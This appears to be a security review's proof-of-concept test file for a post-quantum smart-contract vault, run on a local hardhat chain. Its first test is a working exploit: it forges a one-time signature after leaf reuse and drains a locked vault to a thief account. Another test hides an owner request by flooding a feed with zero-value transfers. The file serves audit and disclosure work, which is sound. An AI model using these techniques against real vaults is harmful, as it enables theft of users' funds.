// Review A PoCs (local hardhat only).
import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import { spawn, execFileSync } from "node:child_process";
import { createHash, randomBytes } from "node:crypto";
import { DatabaseSync } from "node:sqlite";
import { createPublicClient, createWalletClient, createTestClient, http, parseEther, toHex } from "viem";
import { generatePrivateKey, privateKeyToAccount } from "viem/accounts";
import { hardhat } from "viem/chains";
import * as S from "../js/signer-core.mjs";
import { initVaults } from "../scan/vaults.mjs";

const PORT = 18673, RPC = `http://127.0.0.1:${PORT}`;
const A = (n) => JSON.parse(fs.readFileSync(new URL(`../build/${n}.json`, import.meta.url)));
const Vault = A("LatchPQVault"), Factory = A("LatchPQVaultFactory"), Canary = A("LatchCanary"), Mock = A("MockLatch"), Tok = A("MockToken");
const VaultAbi = [...Vault.abi, ...Factory.abi.filter((e) => e.type === "error")];
const chain = { ...hardhat, id: 31337 };
const pub = createPublicClient({ chain, transport: http(RPC) });
const tc = createTestClient({ chain, mode: "hardhat", transport: http(RPC) });
const acct = () => privateKeyToAccount(generatePrivateKey());
const [dep, owner, relayer, thief] = Array.from({ length: 4 }, acct);
const w = (a) => createWalletClient({ account: a, chain, transport: http(RPC) });
const FEES = { maxFeePerGas: 0n, maxPriorityFeePerGas: 0n };
const deploy = async (art, args = []) => (await pub.waitForTransactionReceipt({ hash: await w(dep).deployContract({ abi: art.abi, bytecode: art.bytecode, args, ...FEES }) })).contractAddress;
async function send(from, address, abi, functionName, args = [], value) {
  await pub.simulateContract({ account: from, address, abi, functionName, args, value });
  const r = await pub.waitForTransactionReceipt({ hash: await w(from).writeContract({ address, abi, functionName, args, value, ...FEES }) });
  assert.equal(r.status, "success");
  return r;
}
async function sendRaw(from, address, abi, functionName, args) { // no simulate: lets a reverting tx land on chain
  const { encodeFunctionData } = await import("viem");
  const hash = await w(from).sendTransaction({ to: address, data: encodeFunctionData({ abi, functionName, args }), gas: 3_000_000n, ...FEES });
  return pub.waitForTransactionReceipt({ hash });
}
const now = async () => Number((await pub.getBlock()).timestamp);
const read = (address, abi, functionName, args = []) => pub.readContract({ address, abi, functionName, args });
let node, factory, impl, mock, token;

// ── W4 helpers ──
const sha = (b) => createHash("sha256").update(b).digest();
const u32 = (x) => Buffer.from([x >>> 24, (x >>> 16) & 255, (x >>> 8) & 255, x & 255]);
const coef = (S_, i) => (S_[i >> 1] >> (4 * (1 - (i & 1)))) & 15;
function digits(Q) { let s = 0; for (let i = 0; i < 64; i++) s += 15 - coef(Q, i); const c = (s << 4) & 0xffff; const QC = Buffer.concat([Q, Buffer.from([c >> 8, c & 255])]); return Array.from({ length: 67 }, (_, i) => coef(QC, i)); }
const otsQ = (I, q, C, m) => sha(Buffer.concat([I, u32(q), Buffer.from([0x81, 0x81]), C, m]));
function chainStep(I, q, i, tmp, from, to) { for (let j = from; j < to; j++) tmp = sha(Buffer.concat([I, u32(q), Buffer.from([i >> 8, i & 255]), Buffer.from([j]), tmp])); return tmp; }
function log2p(m) { // exact probability a random digest dominates m (DP over the checksum)
  let dp = new Float64Array(961); dp[0] = 1;
  for (let i = 0; i < 64; i++) { const nd = new Float64Array(961); for (let s = 0; s <= 960; s++) { if (!dp[s]) continue; for (let d = m[i]; d < 16; d++) nd[s + 15 - d] += dp[s] / 16; } dp = nd; }
  let p = 0; for (let s = 0; s <= 960; s++) { if (!dp[s]) continue; const c = (s << 4) & 0xffff; if ((c >> 12) >= m[64] && ((c >> 8) & 15) >= m[65] && ((c >> 4) & 15) >= m[66]) p += dp[s]; }
  return Math.log2(p);
}
const parse = (sigHex) => { const b = Buffer.from(sigHex.replace(/^0x/, ""), "hex"); return { q: b.readUInt32BE(0), C: b.subarray(8, 40), y: Array.from({ length: 67 }, (_, i) => b.subarray(40 + 32 * i, 72 + 32 * i)), tail: b.subarray(2184) }; };

before(async () => {
  node = spawn("npx", ["hardhat", "node", "--port", String(PORT), "--config", "hardhat.config.cjs"], { cwd: new URL("..", import.meta.url).pathname, stdio: "ignore", detached: true });
  for (let i = 0; i < 120; i++) { try { await pub.getBlockNumber(); break; } catch { await new Promise((r) => setTimeout(r, 500)); } }
  for (const a of [dep, owner, relayer, thief]) await tc.setBalance({ address: a.address, value: parseEther("100") });
  mock = await deploy(Mock);
  token = await deploy(Tok);
  const canary = await deploy(Canary, ["0xC5B547b0e21f7BcB77915Fef731c1EAbA11b7490"]);
  factory = await deploy(Factory, [canary, mock, mock, mock, mock, mock, mock]);
  impl = await read(factory, Factory.abi, "implementation");
});
after(() => { try { process.kill(-node.pid); } catch {} });

test("F1: one phrase+index, two policies -> two journals both at leaf 0 -> forged EXIT accepted", async () => {
  const master = S.masterFrom(S.newPhrase(randomBytes(32)));
  const K = S.keygen(master, 31337, 0);
  // what the signer page does on "Build key": policy from the form, vault address, journal looked up BY VAULT ADDRESS
  const PA = S.policy(K, { owner: owner.address });               // first build: GUARDED
  const PB = S.policy(K, { startLocked: true });                   // rebuilt as LOCKED, same phrase, same index 0
  const vA = S.vaultAddress(PA, 31337, factory, impl), vB = S.vaultAddress(PB, 31337, factory, impl);
  assert.notEqual(vA, vB);
  assert.equal(PA.lmsRoot, PB.lmsRoot); assert.equal(PA.lmsI, PB.lmsI); // same one-time key set
  await send(relayer, factory, Factory.abi, "deploy", [PA]);
  await send(relayer, factory, Factory.abi, "deploy", [PB]);
  // vault B holds the funds
  await pub.waitForTransactionReceipt({ hash: await w(dep).sendTransaction({ to: vB, value: parseEther("10"), ...FEES }) });
  await send(dep, token, Tok.abi, "mint", [vB, parseEther("1000")]);

  const jA = S.newJournal(vA), jB = S.newJournal(vB);              // page: (await loadJournal(vault)) || S.newJournal(vault)
  const t0 = await now();
  // user signs on A first; the action fails on chain (vault A is empty), so the bytes are public and leaf 0 is not consumed
  const dA = S.payload.sendHype(owner.address, parseEther("1"));
  const sA = S.sign(jA, K, { chainId: 31337, kind: S.KIND.SEND_HYPE, data: dA, nowSec: t0 });
  // hardhat refuses to mine a reverting tx; on Elysium it would be mined as reverted with these bytes in its calldata
  await assert.rejects(sendRaw(relayer, vA, VaultAbi, "executePQ", [{ kind: 0, payload: S.hex(dA) }, BigInt(sA.deadline), sA.q, sA.sig]), /reverted/);
  assert.equal(Number(await read(factory, Factory.abi, "nextLeaf", [await read(factory, Factory.abi, "keyOf", [vA])])), 0);
  // then signs on B: journal B is fresh, so leaf 0 again (signed by the real signer-core). We pick, among honest random C,
  // one whose pair with A is cheap to forge so this PoC runs in under a minute; see the report for the real distribution.
  const dB = S.payload.sendHype(owner.address, parseEther("50")); // also fails (B holds 10)
  const pa = parse(sA.sig), I = Buffer.from(K.I);
  const mA = Buffer.from(S.message(31337, vA, 0, sA.deadline, 0, S.actionHash(0, dA)));
  const a1 = digits(otsQ(I, 0, pa.C, mA));
  const dlB = t0 + 3600, mB = Buffer.from(S.message(31337, vB, 0, dlB, 0, S.actionHash(0, dB)));
  // Honest C for B is random. To keep this PoC to minutes on a shared 2-core box, keep drawing honest C until the pair
  // is forgeable with <= 2^28 expected work (the report gives the unconditioned cost distribution).
  let CB, lp, tries = 0;
  for (;;) { tries++; CB = randomBytes(32); const dg = digits(otsQ(I, 0, CB, mB)); lp = log2p(a1.map((x, i) => Math.min(x, dg[i]))); if (lp > -28) break; }
  console.log(`honest C draws for B: ${tries}; this pair's forge cost 2^${(-lp).toFixed(1)}`);
  const sB = S.sign(jB, K, { chainId: 31337, kind: S.KIND.SEND_HYPE, data: dB, nowSec: t0, deadline: dlB, random: CB }); // real signer path
  assert.equal(sA.q, 0); assert.equal(sB.q, 0);                      // the same one-time leaf, two different messages
  const pb = parse(sB.sig);
  const yA = pa.y, yB = pb.y;
  const a2 = digits(otsQ(I, 0, pb.C, mB));
  // attacker: EXIT everything in B to the thief, at leaf 0
  const exitData = S.payload.exit(thief.address, [token], []);
  const deadline = (await now()) + 3600;
  const mT = Buffer.from(S.message(31337, vB, 0, deadline, S.KIND.EXIT, S.actionHash(S.KIND.EXIT, exitData)));
  const t = Date.now();
  const mins = a1.map((x, i) => Math.min(x, a2[i]).toString(16)).join("");
  const out = execFileSync(new URL("../grind", import.meta.url).pathname, [I.toString("hex"), mT.toString("hex"), mins, String(Date.now())], { encoding: "utf8" }).trim().split(" ");
  const C = Buffer.from(out[0], "hex"), aT = digits(otsQ(I, 0, C, mT));
  for (let i = 0; i < 67; i++) assert.ok(aT[i] >= Math.min(a1[i], a2[i]));
  console.log(`forgery C found after ${out[1]} trials, ${((Date.now() - t) / 1000).toFixed(1)} s`);
  const y = aT.map((ai, i) => (a1[i] <= ai ? chainStep(I, 0, i, yA[i], a1[i], ai) : chainStep(I, 0, i, yB[i], a2[i], ai)));
  const forged = toHex(Buffer.concat([u32(0), u32(3), C, ...y, pa.tail]));
  const before = await pub.getBalance({ address: thief.address });
  await send(thief, vB, VaultAbi, "executePQ", [{ kind: S.KIND.EXIT, payload: S.hex(exitData) }, BigInt(deadline), 0, forged]);
  assert.equal(await pub.getBalance({ address: vB }), 0n);
  assert.ok((await pub.getBalance({ address: thief.address })) - before === parseEther("10"));
  assert.equal(await read(token, Tok.abi, "balanceOf", [thief.address]), parseEther("1000"));
  console.log("forged EXIT accepted: thief took 10 HYPE and 1000 tokens from LOCKED vault B");
});

test("F2: below 9 leaves the signer refuses EXIT and VETO too; a restore near the end leaves no usable leaf", async () => {
  const master = S.masterFrom(S.newPhrase(randomBytes(32)));
  const K = { key: { I: new Uint8Array(16), T: [] }, SEED: new Uint8Array(32) }; // never reached: canSign refuses first
  const j = S.newJournal("0x0000000000000000000000000000000000000001"); j.next = 1016;
  for (const [kind, data] of [[S.KIND.EXIT, S.payload.exit(thief.address, [], [])], [S.KIND.VETO, new Uint8Array()]])
    assert.throws(() => S.sign(j, K, { chainId: 31337, kind, data, nowSec: 1000 }), /Only 8 leaves left/);
  const r = S.restore("0x0000000000000000000000000000000000000001", 1008, 0);
  assert.equal(r.next, 1016); // chain counter 1008 -> 16 real leaves left, signer refuses everything
  assert.equal(S.canSign(r, 0, 1008).ok, false);
});

test("F4: 100 zero-value transfers push an owner request out of the Atom feed", async () => {
  const K = S.keygen(S.masterFrom(S.newPhrase(randomBytes(32))), 31337, 2);
  const P = S.policy(K, { owner: owner.address });
  const v = S.vaultAddress(P, 31337, factory, impl);
  await send(relayer, factory, Factory.abi, "deploy", [P]);
  await pub.waitForTransactionReceipt({ hash: await w(dep).sendTransaction({ to: v, value: parseEther("5"), ...FEES }) });
  const scan = initVaults({ db: new DatabaseSync(":memory:"), pub, factory, start: 0n, step: 1000n });
  // the thief holds the owner's ECDSA key: asks for everything, then anyone sends 100 transfers of 0 wei
  await send(owner, v, VaultAbi, "request", [{ kind: S.KIND.EXIT, payload: S.hex(S.payload.exit(thief.address, [], [])) }]);
  for (let i = 0; i < 100; i++) await w(thief).sendTransaction({ to: v, value: 0n, ...FEES });
  await scan.sync();
  const f = scan.route(`/vault/${v}/feed.xml`).raw, s = scan.route(`/vault/${v}`);
  console.log(`pending on the page: ${s.pending.map((p) => p.kind)}; feed has 'Owner request': ${/Owner request/.test(f)}; feed entries: ${(f.match(/<entry>/g) || []).length}`);
  assert.equal(s.pending.length, 1);
  assert.equal(/Owner request/.test(f), false);
});

test("F3: indexer leavesLeft counts LeafUsed events per vault, not the key counter", async () => {
  const K = S.keygen(S.masterFrom(S.newPhrase(randomBytes(32))), 31337, 1);
  const P1 = S.policy(K, { startLocked: true }), P2 = S.policy(K, { owner: owner.address });
  const v1 = S.vaultAddress(P1, 31337, factory, impl), v2 = S.vaultAddress(P2, 31337, factory, impl);
  await send(relayer, factory, Factory.abi, "deploy", [P1]); await send(relayer, factory, Factory.abi, "deploy", [P2]);
  const scan = initVaults({ db: new DatabaseSync(":memory:"), pub, factory, start: 0n, step: 1000n });
  const j = S.newJournal(v1);
  // v1: leaf 0, then restore (+8) and leaf 9, then 300 leaves skipped by jumps (simulated by a high q)
  for (const q of [0, 9, 500]) {
    j.next = q; j.inflight = null;
    const s = S.sign(j, K, { chainId: 31337, kind: S.KIND.VETO, data: new Uint8Array(), nowSec: await now() });
    await send(relayer, v1, VaultAbi, "vetoAll", [BigInt(s.deadline), s.q, s.sig]);
  }
  await scan.sync();
  const key = await read(factory, Factory.abi, "keyOf", [v1]);
  const real = 1024 - Number(await read(factory, Factory.abi, "nextLeaf", [key]));
  const s1 = scan.route(`/vault/${v1.toLowerCase()}`), s2 = scan.route(`/vault/${v2.toLowerCase()}`);
  console.log(`real leaves left for the key: ${real}; page shows v1 ${s1.leavesLeft}, v2 (same key) ${s2.leavesLeft}`);
  assert.equal(real, 523); assert.equal(s1.leavesLeft, 1021); assert.equal(s2.leavesLeft, 1024);
});
